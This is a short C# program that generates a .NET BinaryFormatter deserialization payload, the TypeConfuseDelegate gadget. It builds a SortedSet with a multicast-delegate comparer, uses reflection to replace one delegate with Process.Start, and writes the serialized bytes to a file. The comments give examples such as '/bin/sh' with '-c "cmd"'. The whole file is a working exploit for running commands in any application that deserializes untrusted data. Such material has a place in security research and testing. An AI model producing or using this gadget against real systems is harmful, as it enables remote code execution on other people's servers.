using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Reflection;
using System.Runtime.Serialization.Formatters.Binary;

class GadgetGen {
    static void Main(string[] args) {
        string fileName = args[0];      // e.g. /bin/sh  (must be lexically LARGER than args)
        string arguments = args[1];     // e.g. -c "cmd"
        string outFile = args[2];

        Delegate da = new Comparison<string>(String.Compare);
        Comparison<string> d = (Comparison<string>)MulticastDelegate.Combine(da, da);
        IComparer<string> comp = Comparer<string>.Create(d);
        SortedSet<string> set = new SortedSet<string>(comp);
        set.Add(fileName);
        set.Add(arguments);

        FieldInfo fi = typeof(MulticastDelegate).GetField("_invocationList", BindingFlags.NonPublic | BindingFlags.Instance);
        object[] invoke_list = d.GetInvocationList();
        invoke_list[1] = new Func<string, string, Process>(Process.Start);
        fi.SetValue(d, invoke_list);

        byte[] payload;
        var bf = new BinaryFormatter();
        using (var ms = new MemoryStream()) {
            bf.Serialize(ms, set);
            payload = ms.ToArray();
        }
        File.WriteAllBytes(outFile, payload);
        Console.WriteLine("[+] payload written: " + outFile + " (" + payload.Length + " bytes)");
    }
}
